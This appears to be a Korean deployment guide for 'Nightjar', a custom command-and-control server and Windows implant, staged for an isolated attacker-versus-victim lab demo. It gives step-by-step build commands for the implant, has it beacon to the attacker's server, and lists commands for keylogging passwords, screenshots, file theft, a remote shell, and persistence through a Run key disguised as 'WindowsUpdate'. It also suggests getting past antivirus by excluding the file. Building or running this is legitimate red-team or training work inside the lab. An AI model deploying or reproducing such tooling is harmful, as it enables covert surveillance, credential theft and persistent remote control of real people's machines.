# Nightjar 폐쇄망 배포 절차

**이 파일 순서대로 하면 된다.** 각 단계에 ✓ 체크박스가 있다.

---

## 단계 0: 준비물 확인 (인터넷 있는 PC)

- [ ] Windows 10 PC (빌드용, 인터넷 연결)
- [ ] USB 메모리 (최소 1GB)
- [ ] 폐쇄망 Windows 10 PC × 2 (공격자 + 피해자)
- [ ] 폐쇄망 내 LAN 케이블 (두 PC 직결 또는 스위치)

---

## 단계 1: 오프라인 패키지 준비 (인터넷 PC)

```bash
cd nightjar
./build/fetch_offline.sh amd64
```

**결과**: `build/offline-pkg/` 폴더 생성

```
offline-pkg/
├── bin/
│   ├── python-embed.zip     Python 3.11 임베디드 (~10MB)
│   └── uv.zip               uv 패키지 매니저 (~10MB)
├── wheels/                  .whl 파일 (~50개, ~50MB)
│   ├── flask-*.whl
│   ├── cryptography-*.whl
│   ├── pywin32-*.whl
│   ├── pyinstaller-*.whl
│   ├── mss-*.whl
│   ├── pillow-*.whl
│   ├── psutil-*.whl
│   └── ... (의존성 포함)
├── c2/                      C2 서버 소스
├── implant/                 임플란트 소스
├── build/                   빌드 스크립트
├── demo/                    시연 스크립트
├── docs/                    설명 문서
├── DEPLOY.md                이 파일
└── README.md
```

**총 크기**: 약 80~120MB

- [ ] `build/offline-pkg/` 폴더가 생성됨
- [ ] `wheels/` 안에 .whl 파일이 50개 이상 있음
- [ ] `bin/python-embed.zip` 과 `bin/uv.zip` 이 있음

---

## 단계 2: USB 로 반입

```bash
# offline-pkg/ 폴더를 USB 로 복사
cp -r build/offline-pkg /media/usb/
# 또는 Windows: 탐색기에서 드래그
```

- [ ] USB 에 `offline-pkg/` 폴더가 복사됨
- [ ] USB 를 폐쇄망에 반입

---

## 단계 3: 폐쇄망 PC 에 설치 (공격자 + 피해자 각각)

### 3.1 USB 에서 offline-pkg/ 를 PC 로 복사

```
C:\nightjar\          ← USB 에서 сюда
├── bin/
├── wheels/
├── c2/
├── implant/
├── build/
├── demo/
├── docs/
├── DEPLOY.md
└── README.md
```

- [ ] `C:\nightjar\` 폴더에 모든 파일이 복사됨

### 3.2 Git Bash 설치 (없으면)

빌드 스크립트는 bash 로 되어 있다. Git Bash 가 필요:
- Git for Windows 설치: https://git-scm.com/download/win
- 또는 이미 Git Bash 가 있으면 스킵

**대안**: Git Bash 가 없으면 PowerShell 로 수동 실행 (아래 참고)

- [ ] Git Bash 가 있음 (또는 PowerShell 로 대체)

### 3.3 빌드 실행

**Git Bash 사용:**
```bash
cd C:/nightjar
./build/build_offline.sh
```

**PowerShell 사용 (Git Bash 없을 때):**
```powershell
cd C:\nightjar

# 1. Python 임베디드 풀기
Expand-Archive bin\python-embed.zip -DestinationPath python-embed

# 2. _pth 파일 수정 (import site 활성화)
$pyver = "311"
@"
python$pyver.zip
.
Lib/site-packages
import site
"@ | Set-Content "python-embed\python$pyver._pth"

# 3. uv 풀기
Expand-Archive bin\uv.zip -DestinationPath .

# 4. venv 생성
.\uv.exe venv .venv --python .\python-embed\python.exe

# 5. wheel 설치 (오프라인)
.\uv.exe pip install --python .venv\Scripts\python --offline --find-links wheels flask cryptography mss pillow psutil pyinstaller pywin32

# 6. C2 빌드
.venv\Scripts\python -m PyInstaller --onefile --name nightjar-c2 --distpath dist --workpath bw1 --specpath bw1 --hidden-import cryptography c2\server.py

# 7. 임플란트 빌드
.venv\Scripts\python -m PyInstaller --onefile --windowed --name nightjar --distpath dist --workpath bw2 --specpath bw2 --hidden-import win32api --hidden-import win32con --hidden-import win32gui --hidden-import pythoncom --hidden-import mss --hidden-import PIL --hidden-import cryptography implant\main.py
```

**빌드 중 에러가 있으면**:
- `wheels/` 에 필요한 .whl 가 없는지 확인
- Python 버전 불일치: `wheels/` 의 .whl 이름에 `cp311` 이 포함되어야 함 (Python 3.11)
- 아키텍처 불일치: `win_amd64` vs `win_arm64`

- [ ] `dist/nightjar-c2.exe` 생성됨
- [ ] `dist/nightjar.exe` 생성됨

---

## 단계 4: 네트워크 설정 (폐쇄망)

두 PC 를 LAN 으로 연결:

**방법 A: 직결 (케이블 1개)**
- 공격자 PC: `192.168.1.10 / 255.255.255.0`
- 피해자 PC: `192.168.1.20 / 255.255.255.0`

**방법 B: 스위치/허브**
- 공격자 PC: `192.168.1.10 / 255.255.255.0`
- 피해자 PC: `192.168.1.20 / 255.255.255.0`
- (다른 PC 도 같은 서브넷)

**Windows 네트워크 설정:**
1. 설정 → 네트워크 → Ethernet → IP 할당 → 수동
2. IP 주소: `192.168.1.10` (공격자) / `192.168.1.20` (피해자)
3. 서브넷: `255.255.255.0`
4. 게이트웨이: 비움

**확인:**
```bash
# 공격자 PC 에서
ping 192.168.1.20

# 피해자 PC 에서
ping 192.168.1.10
```

- [ ] 양방향 ping 성공

---

## 단계 5: 시연

### 5.1 [공격자 PC] C2 서버 기동

```bash
cd C:\nightjar\dist
./nightjar-c2.exe --port 8443 --no-tls
```

출력:
```
[*] Nightjar C2 (HTTP) http://0.0.0.0:8443
[*] 웹 UI: http://0.0.0.0:8443
```

브라우저에서: `http://192.168.1.10:8443`

- [ ] C2 서버 실행 중
- [ ] 브라우저에서 웹 UI 접속 성공 (에이전트 목록 비어있음)

### 5.2 [피해자 PC] 임플란트 기동

```bash
cd C:\nightjar\dist
./nightjar.exe --c2-url http://192.168.1.10:8443
```

출력:
```
[*] Nightjar implant → http://192.168.1.10:8443
[beacon] registered as <uuid>
```

- [ ] 임플란트 체크인 성공
- [ ] 공격자 PC 웹 UI 에서 에이전트 1개 보임

### 5.3 [공격자 PC] 명령 시연 (웹 UI)

브라우저: `http://192.168.1.10:8443`

| 순서 | 클릭 | 설명 |
|------|------|------|
| 1 | 에이전트 카드 클릭 | 상세 화면 |
| 2 | `sysinfo` | OS, IP, 사용자, 호스트명 |
| 3 | `screenshot` | 현재 화면 (PNG 다운로드) |
| 4 | `keylog_start` | 키로깅 시작 |
| 5 | (피해자 PC 에서 키보드 입력) | 이메일, 비밀번호 등 |
| 6 | `keylog_stop` | 입력된 키 확인 |
| 7 | `file_list` | 홈 디렉토리 파일 목록 |
| 8 | `file_read` | 특정 파일 내용 |
| 9 | `proc_list` | 프로세스 목록 |
| 10 | `shell` | `whoami` 등 명령 실행 |
| 11 | `persist` | Run 키 등록 (유지) |
| 12 | `exit` | 임플란트 종료 |

- [ ] 모든 명령 정상 응답
- [ ] screenshot PNG 다운로드 확인
- [ ] keylog 로 입력된 키 확인
- [ ] file_list 로 파일 목록 확인
- [ ] shell 로 명령 실행 확인

### 5.4 [대안] 자동 시연

```bash
cd C:\nightjar
./demo/demo.sh
```

C2 기동 → 임플란트 기동 → 명령 자동 전송 → 결과 출력 (전부 자동)

- [ ] demo.sh 정상 종료

---

## 단계 6: 정리

```bash
# [피해자 PC] 임플란트 종료 (웹 UI 에서 exit 또는 Ctrl+C)
# [공격자 PC] C2 서버 종료 (Ctrl+C)

# Run 키 정리 (persist 했다면)
# [피해자 PC]
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v WindowsUpdate /f
del "%LOCALAPPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\WindowsUpdate.lnk"
```

- [ ] 임플란트 종료
- [ ] C2 서버 종료
- [ ] Run 키/Startup 정리 (필요시)

---

## 문제 해결

| 증상 | 원인 | 해결 |
|------|------|------|
| `uv: command not found` | Git Bash 안 풀림 | `bin/uv.zip` 을 `unzip` |
| `No module named flask` | wheel 설치 안 됨 | `uv pip install --offline --find-links wheels flask` |
| `pywin32 install fail` | Python 버전 불일치 | wheels 에 `cp311` wheel 있는지 확인 |
| C2 기동 후 웹 UI 안 열림 | 방화벽 | Windows 방화벽에서 8443 포트 허용 |
| 임플란트 체크인 안 됨 | IP/포트 오류 | `ping <공격자IP>` 확인, `--c2-url` 의 IP/포트 확인 |
| `nightjar.exe` 더블클릭 시 창이 바로 닫힘 | `--windowed` 모드 | 콘솔에서 실행: `nightjar.exe --c2-url ...` |
| AV 가 .exe 를 잡음 | PyInstaller 시그처 | AV 제외 또는 `--no-tls` + HTTP 로 |

---

## 파일 목록 (반입물)

| 파일 | 크기 | 용도 |
|------|------|------|
| `bin/python-embed.zip` | ~10MB | Python 3.11 임베디드 |
| `bin/uv.zip` | ~10MB | uv 패키지 매니저 |
| `wheels/*.whl` | ~50MB | Python 의존성 (50개) |
| `c2/` | ~20KB | C2 서버 소스 |
| `implant/` | ~30KB | 임플란트 소스 |
| `build/` | ~10KB | 빌드 스크립트 |
| `demo/` | ~5KB | 시연 스크립트 |
| `docs/` | ~10KB | 설명 문서 |
| **합계** | **~80MB** | |
